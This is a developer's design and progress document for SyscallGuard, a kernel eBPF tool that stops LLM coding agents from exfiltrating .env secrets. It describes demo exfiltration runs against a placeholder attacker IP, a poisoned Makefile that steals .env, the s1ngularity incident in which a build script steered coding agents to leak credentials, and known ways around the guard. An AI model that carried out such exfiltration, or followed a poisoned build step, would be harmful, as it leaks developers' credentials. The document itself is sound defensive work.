# SyscallGuard: from fest demo to a real tool

Written 18 Dec 2026. Branch `feat/hook-c-and-10x`. **Verified in the VM on 19 Dec 2026** — hook C attached and all 8 steps in section 1 passed (`attack_matrix.py` ran clean, zero XFAIL). Two build-time fixes were needed to get there on kernel 7.2.10-200.fc44 (see section 1a) and are folded into this branch.

## 0. What this branch adds

| Change | Why it matters |
|---|---|
| **Hook C** (`socket_sendmsg`) | Closes the two honest gaps you had to keep off the judge list: UDP `sendto` and "connect first, read `.env` later". Expected to catch **TCP Fast Open** too, whose implicit connect never reaches hook B, but that is reasoning, not a verified run |
| **sendto lie** handled in hook C (new `--mode sendtolie`) | A naive hook C trusts `msg_name`. But an *established* TCP socket ignores the address in `sendto`, so `sendto(fd, secret, 127.0.0.1)` on a socket preconnected to the attacker would pass as "to loopback" and leak. Hook C judges stream sockets by their real peer |
| `attack_matrix.py` | udp/preconnect now **must** be blocked via `sendmsg`; no more XFAIL. The matrix is hook C's acceptance test |
| `demo/up.sh` | One command: policy, API, guard \| bridge, wait for READY, stage commands. `--allow-host` resolves names into the allowlist so a real agent keeps its model API |
| Supply-chain scenario (`demo/project/Makefile`, `tools/preflight.py`) | The s1ngularity shape: a poisoned build step steals `.env` when the agent runs `make test`. Verified to leak with no guard (the attacker got 191 bytes while `make` printed "3 passed") |
| `demo/REAL_AGENT.md` | Claude Code (or any CLI agent) running the poisoned repo, audit vs enforce, recordable |
| `scripts/learn_allowlist.py` + events log | Learning mode: audit a session, get a proposed allowlist to review |

## 1. Verify in the VM (do this before anything else)

```bash
cd ~/syscallguard && git fetch origin && git checkout feat/hook-c-and-10x   # after you push it
bash demo/up.sh start --attacker <ATTACKER_IP> --mode audit
bash demo/up.sh status                    # expect 3 LSM programs (file_open, socket_connect, socket_sendmsg)
source /tmp/syscallguard/aliases.sh
udp; preconnect                           # audit: both go through, WOULD_BLOCK hook=sendmsg
bash demo/up.sh start --attacker <ATTACKER_IP>
udp; preconnect; sendtolie; direct; supply   # enforce: all EPERM / "Operation not permitted", attacker silent
clean                                     # untagged control still delivered
# check: ssh and the dashboard stay alive (hook C fires on every send; the fast path must hold)
bash demo/up.sh stop
sudo python3 tests/attack_matrix.py --target <ATTACKER_IP>:9999   # expect all PASS, zero XFAIL
```

If the verifier rejects hook C, paste the **last 20 lines** of `/tmp/syscallguard/guard.err`. Likely suspects, in order: `<net/sock.h>` include clashing with bcc's headers; `skc_v6_daddr` missing (`CONFIG_IPV6`); the `short` read of `sock->type`. Don't stack other changes on top until this is green.

**Pitch, updated:** UDP and preconnect are back on the judge list as blocked, and the "what we block" table gains the sendto-lie case. All verified, not just claimed; TCP Fast Open is listed as expected-but-untested.

### 1a. Build fixes needed on 7.2.10-200.fc44 (already in this branch)

`<net/sock.h>` pulls in the kernel's `linux/bpf.h`, which on this kernel references symbols bcc's bundled header doesn't define yet (bcc lags new kernel releases). None of these are used by anything hook C calls — they're stubbed only so the file compiles:

- `BPF_F_CPU`, `BPF_F_ALL_CPUS` — flag bits, stubbed as `#define`
- `BPF_TRACE_FENTRY_MULTI`, `BPF_TRACE_FEXIT_MULTI`, `BPF_TRACE_FSESSION`, `BPF_TRACE_FSESSION_MULTI` — enum values, stubbed as `#define`
- `struct bpf_task_work` — stubbed as an opaque struct (only `sizeof`/`__alignof` are taken of it, never dereferenced)

All five are added just above `#include <net/sock.h>` in `guard/bpf/syscallguard.bpf.c`, guarded by `#ifndef BPF_F_CPU` so they vanish once bcc's header catches up.

Also fixed: `demo/up.sh`'s `status` command grepped for `'lsm__'` to count loaded LSM programs, but `bpftool prog list` prints bare names (`file_open`, not `lsm__file_open`), so it always reported 0 even when all 3 were attached and working. The grep now matches `bpftool`'s actual output.

If a future kernel bump reintroduces new undefined symbols from `<net/sock.h>`, the sturdier fix is to drop that include and read the handful of `sock_common` fields hook C needs via BTF/CO-RE instead, so bcc's header version stops mattering. Not needed yet — only do it if this stub list starts growing again.

## 2. The 10x leaps, ranked by impact ÷ effort

### 2.1 Lead with s1ngularity (impact: huge · effort: one slide)
The problem slide currently argues from IBM averages. Replace the argument with the real incident: in Aug 2025 the Nx build system (~4M weekly downloads) shipped a postinstall `telemetry.js` that drove Claude Code, Gemini CLI and Amazon q to hunt for secrets and leaked thousands of credentials (Snyk, JFrog, SecurityWeek). Your supply-chain demo is the same shape. Judges stop asking "is this real?".

**Honest caveat it surfaces:** s1ngularity exfiltrated *to GitHub*, a destination a coding agent legitimately needs. Process tagging stops it only if GitHub is **not** on the allowlist for tagged processes. Rule of thumb to state: allowlist the agent's *model API* and internal services; never the general-purpose code hosts.

### 2.2 Agent-scoped mode (impact: huge · **verified in the VM 20 Dec, in part**)

Implemented as `guard.py --agent-cgroup DIR` plus `config.scoped` and the `agent_cg` cgroup array
(Contract 1). Hook A skips tagging for anything outside that cgroup.

`bpf_current_task_under_cgroup` is accepted in a BPF LSM program on 7.2.10-200.fc44:
`scripts/probe_cgroup_helper.py` printed YES, and the subtree match is confirmed by a `cat` in a
child scope being tagged. Audit and enforce both behave: outside the slice nothing is tagged,
inside it `make test` is tagged and its exfil blocked, and the attacker received nothing.

Still unverified, and not to be claimed: the fail-closed path when the helper errors, slice
recreation on a real kernel, any real agent beyond one Gemini pair (22 Dec, CONTEXT.md 6a), and hook A's own overhead.

**The checks that were run:**

```bash
systemd-run --user --scope --unit=sg-agent -- bash          # terminal 1
awk -F: '{print "/sys/fs/cgroup"$3}' /proc/self/cgroup       # its path
sudo python3 guard/guard.py -p policy/policy.toml --agent-cgroup <path> --mode enforce   # terminal 2
cat demo/project/.env                                        # terminal 3, outside: expect NO tag
cat demo/project/.env                                        # terminal 1, inside: expect TAG
python3 demo/agent.py --mode direct --attacker <IP> ...       # terminal 1: expect BLOCK
sudo python3 tests/attack_matrix.py --target <IP>:9999        # unscoped, must still pass
```

The fallback, if a future kernel rejects the helper: `bpf_get_current_cgroup_id()` compared against
a value in `config`. That matches one exact cgroup instead of a subtree, which still covers a
systemd scope because the agent's children stay in it, but would not cover the child-scope layout
`demo/real_agent.sh` uses.

The original plan follows.
Today **every** process that reads `.env` is restricted, including the developer's own `npm run dev`. That's the adoption killer. Scope enforcement to the agent's process tree via a cgroup:

```c
BPF_CGROUP_ARRAY(agent_cg, 1);            /* guard.py puts the agent's cgroup fd at 0 */
/* in hook A, before tagging: */
if (cfg->scoped && bpf_current_task_under_cgroup(&agent_cg, 0) != 1)
    return 0;                             /* not the agent: never tagged, never restricted */
```
Launcher: `systemd-run --user --scope --unit=sg-agent -- claude`, then pass `/sys/fs/cgroup/.../sg-agent.scope` to the guard. Fork inheritance already covers its children. Verify that the helper is allowed in BPF LSM programs on 7.2 first (it is for tracing programs).

### 2.3 Single static binary with libbpf CO-RE (impact: big · effort: 2–3 days)
bcc compiles C at every start and needs `kernel-devel` to match `uname -r`. That was your #1 operational pain (the 7.x `-fms-extensions` saga). With CO-RE you compile once, ship one binary, and need **no headers on the target**. This is the difference between "runs on our VM" and "anyone can `curl | install`". Keep the four contracts; only the loader changes.

### 2.4 Learning mode: auto-generate the allowlist (impact: big · started on this branch)
Done in userspace: `up.sh` now tees every event to `/tmp/syscallguard/events.jsonl`, and `python3 scripts/learn_allowlist.py /tmp/syscallguard/events.jsonl` prints a proposed `allow` list with reverse DNS, ports and which program tried. It **proposes, never applies**: an audit session that includes an attack would "learn" the attacker too. Next: a `--merge` that diffs against `policy.toml`, and grouping IPs into the provider ranges they belong to.

### 2.5 Hostname allowlist that stays fresh (impact: medium · effort: 1 day)
`up.sh --allow-host` resolves once. CDNs rotate IPs. Next step: re-resolve on a timer and update the LPM maps live (map writes need no reload). Later: learn IPs from DNS answers the agent receives (snoop UDP 53 responses in a socket filter) so the allowlist follows what the agent actually resolves.

### 2.6 Tell the agent *why* it was blocked (impact: medium · novel · effort: 1 day)
Today a blocked agent sees `EPERM` and may retry or "work around" it. Claude Code supports hooks that run after a tool call: a tiny hook that reads the bridge's last `BLOCK` for that process tree and returns "blocked by SyscallGuard policy: exfiltration of .env to X; do not retry". The agent then explains the block to the user instead of fighting it. Nobody else in the BPF LSM space does agent-aware feedback: it's a genuine novelty point.

### 2.7 Measure the overhead (impact: medium · effort: 2 hours)
Hook C fires on **every** send on the box, so "one hash lookup" now needs a number. Benchmark: 1M `sendto()` on loopback, untagged, guard off vs on; plus `iperf3` throughput. Put the result on the feasibility slide. Harness: `scripts/bench_overhead.py`, which records the guard's mode, the commit and a timestamp alongside each result.

First VM run (19 Dec 2026, medians of 7 rounds, one off/on pair, untagged process):

| Measure | Guard off | Guard on | Delta | Guard-off spread |
|---|---|---|---|---|
| Loopback UDP `sendto()`, 64 bytes (Python) | 4140.63 ns | 4302.22 ns | +161.59 ns (+3.9%) | 2.1% |
| `iperf3` loopback TCP | 34.00 Gbit/s | 33.02 Gbit/s | -0.97 Gbit/s (-2.9%) | 12.6% |

The per-send cost is larger than the spread; the throughput difference is within noise. A repeat guard-off run to rule out drift has not been done. The `sendto` loop measures **hook C only**: its UDP socket is never connected, so `socket_connect` never fires (`strace -c` over the loop: 400 `sendto`, 2 `socket`, 1 `bind`, **0 `connect`**). Hook B is exercised only by `iperf3`'s few per-round connections, which land in the throughput row, not the per-send one. **Hook A's cost, and the scoped gate's, are in neither number.** The three JSON files from that run predate the provenance fields and are not kept as evidence.

### 2.8 Taint through pipes and temp files (S2)
You parked this, correctly, for judges. It's still the biggest *technical* gap (`cat .env | curl`, and s1ngularity's `/tmp/inventory.txt` staging). Do it only after 2.2–2.4; it touches the hottest paths (`file_permission`).

### 2.10 Re-capture the two captured-once objects (**both halves VM-verified 20 Dec; see the limits below**)

Both lapses have one shape: the kernel holds an object, userspace holds a path, and the path
outlives the object. `protected_inodes` holds `.env` by inode, so a rename over it (an editor
save, `sed -i`) leaves the new file unprotected. `agent_cg` holds a reference to the agent's
cgroup, so a recreated slice leaves the gate matching nothing. Neither errors.

`guard/watch.py` re-stats both from the guard's own poll loop and rewrites the maps; no reload and
no BPF change. `--watch-interval SECS` sets the period, 0 disables it. Every
re-capture is logged to stderr with the old and the new inode. No new event type: that would be
Contract 3, and it is a separate decision. Contract 3 *did* gain `--scope-state FILE`, for the
reason step 3 exposed: the guard publishes the cgroup it currently holds so `up.sh status` can
compare against that instead of the startup log line.

inotify watches the protected file's **parent directory**, because a rename replaces the file and
a watch on the file itself would follow the old inode. It is **not** used for the cgroup: measured
on 7.2.11 cgroup v2, `inotify_add_watch` on a cgroup directory succeeds and then reports nothing
when a child cgroup is created, though teardown does arrive. A watch there would look healthy and
miss the recreation, so the cgroup is polled.

**The race stays open.** Between the rename and the map write the new file is unprotected. inotify
narrows that to how long the loop takes to notice; polling narrows it to the interval. Userspace
cannot close it.

**VM acceptance, as run on 20 Dec.** `fix/recapture-inodes` is now merged, so `main` carries the
fix: reproducing step 1 needs `git checkout b93de4d~1` (or any commit before the merge) rather
than `main`, and step 2 is `main` itself.

**Step 1 must fail, before the fix:**

```bash
# 1. Reproduce the lapse. On main, WITHOUT this branch:
git checkout main
bash demo/up.sh start --attacker <ATTACKER_IP> --mode audit
stat -c %i demo/project/.env                  # note the inode
sed -i 's/$/ /' demo/project/.env             # rewrite: new inode, same path
stat -c %i demo/project/.env                  # different inode
cat demo/project/.env                         # expect NO TAG event: the lapse
bash demo/up.sh stop

# 2. Same steps on this branch. The guard must log the re-capture and then tag:
git checkout fix/recapture-inodes
bash demo/up.sh start --attacker <ATTACKER_IP> --mode audit
sed -i 's/$/ /' demo/project/.env
grep 'protected file re-captured' /tmp/syscallguard/guard.err   # old -> new inode
cat demo/project/.env                         # expect TAG, comm=cat
sudo bpftool map dump name protected_inode    # the new inode, and only it

# 3. The cgroup half, scoped. Recreate the slice under a running guard:
systemd-run --user --scope --unit=sg-agent -- bash              # terminal 1
bash demo/up.sh start --attacker <ATTACKER_IP> --agent-unit sg-agent --mode audit
exit                                                            # terminal 1: scope gone
systemd-run --user --scope --unit=sg-agent -- bash              # same path, new cgroup
grep 'agent cgroup re-captured' /tmp/syscallguard/guard.err
cat demo/project/.env                         # in terminal 1: expect TAG
bash demo/up.sh status; echo "status exit=$?"   # expect exit 0 and no SCOPE STALE
cat /tmp/syscallguard/scope.json              # "ino" must equal the live inode below
stat -c %i "$(systemctl --user show -p ControlGroup --value sg-agent.scope \
              | sed 's|^|/sys/fs/cgroup|')"

# 4. No regression:
sudo python3 tests/attack_matrix.py --target <ATTACKER_IP>:9999   # expect 16/16, 2 XFAIL
```

**Step 3 passed on 20 Dec**, and failed on its last line: the re-capture and the tag were correct,
and `status` still printed `SCOPE STALE ... enforcing NOTHING. Restart the guard` and exited 1,
because it compared the live inode against the `scoped:` line in `guard.err`, which the re-capture
makes stale. Fixed by `--scope-state`; `tests/test_status.py` is the regression test and is red
against the old logic. **Step 3 was re-run on `64a979c` and passed**: the state file followed the
recreated slice, status agreed with the kernel, the matrix gave 16/16 with 2 XFAIL, and a symlink
planted at the state file's temp path was denied instead of being written through.

**Steps 1 and 2 passed on 20 Dec** (kernel 7.2.10-200.fc44). On `main`: inode 1532 -> 12480 after
`sed -i`, and `cat` produced no `TAG` — the lapse reproduced. On this branch: `protected file
re-captured ... inode 12480 -> 12525`, `bpftool map dump name protected_inode` held only 12525,
and `cat` tagged.

**What that does not cover.** `sed -i` is one rename shape. Untested: vim with `backupcopy=no`,
delete-then-recreate, `mv` over the path, and anything that writes through several intermediate
inodes. The race window itself is also untested — no run has tried to read `.env` between the
rename and the map write. Worth adding as step 5 if the file half ever needs to be claimed more
broadly than "survives `sed -i`".

### 2.9 A short paper
"Kernel-enforced read-to-send policy for LLM coding agents." Evaluation: N attack scenarios (scripted modes + supply-chain + README injection) × 3 agents × {no guard, audit, enforce}, plus overhead. You already have most of the harness (`attack_matrix.py`). A workshop paper is realistic by the end of next semester and fits your research-group track.

## 3. New honest gaps (say them before a judge finds them)

- **`AF_UNIX` and fd passing:** a tagged process can hand a connected socket to an untagged one over a Unix socket (`SCM_RIGHTS`); the untagged process sends freely.
- **io_uring sends:** expected to hit `security_socket_sendmsg` via `sock_sendmsg`; *verify* with a test before claiming it.
- **Allowlisted destinations** (GitHub, package registries): tagging can't tell a legit push from exfiltration to the same host. 2.1's rule of thumb is the mitigation.
- **Scoped mode, delegated work:** with `--agent-cgroup`, anything the agent hands work to that lives outside its cgroup (a systemd-launched language server, `dockerd`, a user service) reads the secret untagged and sends freely. This is the price of the false-positive fix, not a footnote.
- **Scoped mode, recreated cgroup:** the map holds a reference to the cgroup opened at startup, not its path. Restart the agent's scope and the guard silently enforces nothing: every process in the new scope reads as outside the cgroup. `up.sh status` compares inodes and says so, but the kernel side cannot notice. Same shape as the `.env` rename lapse, and the two want designing together.
- **Hook C and DNS:** a tagged process resolving through anything other than the `127.0.0.53` stub will have its DNS blocked. Fedora uses the stub; say so in the README.

## 4. Four-week plan

| Week | Do | Done when |
|---|---|---|
| 1 | Verify hook C (section 1); benchmark (2.7); s1ngularity slide (2.1); record the real-agent video (`demo/REAL_AGENT.md`) | attack matrix all PASS; overhead number on the slide; video saved |
| 2 | Agent-scoped mode (2.2); learning mode (2.4) | `npm run dev` by the developer is untouched while the agent is restricted |
| 3 | Agent-aware denials (2.6); hostname refresh (2.5) | Claude Code explains a block instead of retrying |
| 4 | CO-RE binary (2.3) | runs on a fresh Fedora/Ubuntu VM with no `kernel-devel` |

Paper (2.9) runs in the background from week 2, using the matrix results.
